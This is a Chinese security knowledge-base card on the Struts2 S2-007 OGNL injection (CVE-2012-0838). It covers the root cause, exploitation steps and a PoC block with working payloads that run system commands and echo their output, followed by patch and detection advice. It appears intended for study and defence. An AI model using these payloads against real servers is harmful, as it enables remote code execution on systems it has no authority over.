---
id: web-java-framework-struts2-s2-007-conversion-error-override-ognl-rce
title: Struts2 S2-007：类型转换失败时 ConversionErrorInterceptor.getOverrideExpr 把用户值包进单引号存入 overrides，UI 标签回填时 OGNL 求值 RCE
type: scenario
domain: web
path: web/java/framework/struts2
technique: struts2-s2-007-conversion-error-override-ognl-rce
tags:
- struts2
- s2-007
- cve-2012-0838
- ognl
- rce
- java
- type-conversion
- interceptor
- xwork
cve:
- CVE-2012-0838
severity: critical
confidence: high
affected_versions: Struts 2.0.0 - Struts 2.2.3（原文漏洞概要；复现环境 Apache Tomcat 8.5.47 + struts-2.0.8）
status: verified
created: '2026-11-21'
updated: '2026-11-22'
verification:
  verified_by: verifier-V999
  verified_at: '2026-11-22T00:23:43+08:00'
  notes: 已对照原文核对：影响版本 Struts 2.0.0 - 2.2.3、复现环境 Tomcat 8.5.47+struts-2.0.8、UserAction.age Integer 1-150 校验触发转换错误、ConversionErrorInterceptor.intercept 取 fakie/getOverrideExpr 单引号包裹、写入 OgnlValueStack.overrides、UI 结束标签回填时 OGNL 求值、三组 payload(弹计算器/取路径/ifconfig 回显)、xwork-2.2.3.1 用 StringEscapeUtils.escapeJava() 修复均与原文一致；8 张图全部核对（对比图 04/08 显示 2.0.3 的 getOverrideExpr 为 "+value+"、2.2.3.1 改为 escapeJava，图 07 计算器弹出）。说明：原文未写 CVE，cve 字段 CVE-2012-0838 为 S2-007 的公开标准映射（非原文逐字）；图 04 实际实现位于 struts2-core 的 StrutsConversionErrorInterceptor 子类，卡内统称 ConversionErrorInterceptor.getOverrideExpr 属简化但语义无误；affected_versions 与原文「影响版本」一致，保留。无 sources/URL；路径 web/java/framework/struts2 合法；wikilink 目标均存在。dedup：库中无既有 S2-007 卡，与 S2-001/S2-059/S2-016 等 verdict=related，非同链重复。未执行 payload。
url: /docs/web/java/framework/struts2/web-java-framework-struts2-s2-007-conversion-error-override-ognl-rce/
draft: false
kb_aliases:
- S2-007
- Struts2-007
- CVE-2012-0838
- 类型转换错误 OGNL 注入
- getOverrideExpr
- OgnlValueStack.overrides
- 回填值 OGNL 求值
---

## 一句话结论

Struts2 S2-007（影响 2.0.0–2.2.3）：当 Action 的强类型属性（如校验范围为 1–150 的 `Integer age`）收到非数字字符串时会触发类型转换错误，`ConversionErrorInterceptor.intercept()` 把用户原始值经 `getOverrideExpr()` 在两侧拼接单引号后存入 `fakie` 并写入 `OgnlValueStack.overrides`；页面 UI 标签回填该字段时从 `overrides` 取值并交给 OGNL 求值，提交 `'+(...)+'` 闭合单引号即可注入任意 OGNL 表达式执行系统命令（如 `'+(#context["xwork.MethodAccessor.denyMethodExecution"]=false,@java.lang.Runtime@getRuntime().exec("deepin-calculator"))+'`，旧版本再加 `#_memberAccess["allowStaticMethodAccess"]=true`）。

## 原理

- **参数与类型转换**：Struts2 把 HTTP 参数注入 Action 属性，而 HTTP 值只能是字符串；当属性是 `Integer` 等强类型时框架做类型转换。原文的 `UserAction.age` 为 `Integer` 且 XML 校验规则限定 1–150，提交非数字字符串即触发转换错误。
- **ConversionErrorInterceptor 处理**：转换错误的专门拦截器 `ConversionErrorInterceptor.intercept()` 把用户提交的原始值取出，先经 `getOverrideExpr()` 处理——该方法在值两侧拼接单引号——再存入 `fakie`，最后写入 `OgnlValueStack.overrides`（覆盖值表）。
- **回填时的二次解析**：页面渲染 Struts2 UI 标签（结束标签解析阶段）需要回填字段时，如果 `OgnlValueStack.overrides` 中存有该字段，就先从 overrides 取出该值，再交给 OGNL 求值。此时值形如 `'用户输入'`；攻击者在输入中放 `'+(恶意表达式)+'` 即可提前闭合单引号，把中间内容作为 OGNL 表达式执行——代码执行点就在这里。
- **payload 关键开关**：OGNL 默认禁止方法执行/静态方法访问，payload 内通过 `#context["xwork.MethodAccessor.denyMethodExecution"]=false` 关闭方法访问限制；老版本（如 2.0.8）还需 `#_memberAccess["allowStaticMethodAccess"]=true` 才能用 `@java.lang.Runtime@getRuntime()` 静态调用。执行结果通过 `#context.get("com.opensymphony.xwork2.dispatcher.HttpServletResponse").getWriter().write(...)` 写回响应；命令输出用 `Scanner(...).useDelimiter("\\Z").next()` 读取。
- **官方修复**：xwork-2.2.3.1 起在 `getOverrideExpr` 中使用 `org.apache.commons.lang.StringEscapeUtils.escapeJava()` 转义用户字符串，破坏引号闭合与表达式注入。
- 与 S2-001 的区别：S2-001 是表单校验失败回填时对 `%{...}` 的 OGNL 求值（UIBean.evaluateParams → translateVariables）；S2-007 的入口是**类型转换错误**经 ConversionErrorInterceptor 的 overrides 机制，payload 形态为 `'+(...)+'`，属于不同的拦截器与数据流。

## 触发条件

- Struts2 版本在 2.0.0–2.2.3（复现用 struts-2.0.8 + Tomcat 8.5.47）；
- Action 存在强类型属性并配置了类型转换/校验（如 `Integer age` 范围校验）；
- 攻击者可向该属性提交参数并触发转换错误；
- 页面使用 Struts2 UI 标签回填该字段（走 OgnlValueStack.overrides 的二次求值）；
- OGNL 的方法执行/静态方法限制可被 payload 内的上下文赋值关闭（默认配置下即可）。

## 利用步骤

1. 找到带强类型属性与校验规则的 Action 参数（如 `age` 为 1–150 的 Integer），提交普通字符串（如 `abc`）触发类型转换错误，观察页面回显的错误/回填值。
2. 先探测表达式执行：提交 `'+(1+1)+'` 观察回填位置是否出现 `2`（或根据页面表现判断）。
3. 执行命令（原文弹计算器）：提交 `'+(#context["xwork.MethodAccessor.denyMethodExecution"]=false,@java.lang.Runtime@getRuntime().exec("deepin-calculator"))+'`；老版本加 `#_memberAccess["allowStaticMethodAccess"]=true`。
4. 读绝对路径：`'+(#context["xwork.MethodAccessor.denyMethodExecution"]=false,#req=@org.apache.struts2.ServletActionContext@getRequest(),#response=#context.get("com.opensymphony.xwork2.dispatcher.HttpServletResponse").getWriter().write(#req.getRealPath('/')))+'`。
5. 命令回显：把 `exec('ifconfig').getInputStream()` 交给 `Scanner(...).useDelimiter("\\Z").next()`，再写入 `HttpServletResponse` 的 writer。
6. 注意不同小版本的 `_memberAccess`/静态方法开关差异；失败时先确认页面是否使用了 UI 标签回填与错误跳转。

## PoC

```text
# 弹计算器（Struts 2.0.8 实测）
'+(#_memberAccess["allowStaticMethodAccess"]=true,#context["xwork.MethodAccessor.denyMethodExecution"]=false,@java.lang.Runtime@getRuntime().exec("deepin-calculator"))+'

# 读取 Web 绝对路径并回显
'+(#_memberAccess["allowStaticMethodAccess"]=true,#context["xwork.MethodAccessor.denyMethodExecution"]=false,#req=@org.apache.struts2.ServletActionContext@getRequest(),#response=#context.get("com.opensymphony.xwork2.dispatcher.HttpServletResponse").getWriter().write(#req.getRealPath('/')))+'

# 执行命令并回显
'+(#_memberAccess["allowStaticMethodAccess"]=true,#context["xwork.MethodAccessor.denyMethodExecution"]=false,#response=#context.get("com.opensymphony.xwork2.dispatcher.HttpServletResponse").getWriter().write(new java.util.Scanner(@java.lang.Runtime@getRuntime().exec('ifconfig').getInputStream()).useDelimiter("\\Z").next()))+'
```

说明：参数提交到存在类型转换错误的字段（原文为 Integer age，范围校验 1–150）；原文以弹计算器与回显验证，本卡未复跑。

## 变体与关联

- 同为“回填值被 OGNL 二次求值”的 S2-001：[[web-java-framework-struts2-s2-001-form-repopulate-ognl-rce]]（UIBean 回填 `%{...}`）；其它 Struts2 OGNL 入口见 [[web-java-framework-struts2-actionproxy-ognl-injection]]、[[web-java-framework-struts2-s2-016-legacy-version-ognl-rce]]。
- OGNL 被 WAF 拦截时的 `%{}`/`${}` 互换、双写大括号、字符串拼接绕过：[[web-java-framework-struts2-ognl-waf-bypass-dollar-brace-plus-concat]]。
- 修复演进：xwork-2.2.3.1 用 `StringEscapeUtils.escapeJava()` 转义 overrides 值，终结 `'+(...)+'` 闭合。

## 检测与防御

- **升级/修复**：升级到 Struts 2.2.3.1 及以上（或官方修复版本）；无法升级时避免将用户输入经 ConversionErrorInterceptor 回填到 UI 标签，或对回填值做 HTML/OGNL 转义。
- **配置**：关闭 OGNL 静态方法访问与宽泛的方法执行权限；禁用不需要的 UI 标签回填；对参数做类型白名单校验。
- **检测**：请求参数出现 `'+(`、`#context[`、`#_memberAccess`、`@java.lang.Runtime@`、`getRuntime`、`denyMethodExecution` 等特征；转换错误页/回填响应中出现表达式计算结果；随后进程创建（deepin-calculator/sh/ifconfig 等）告警。
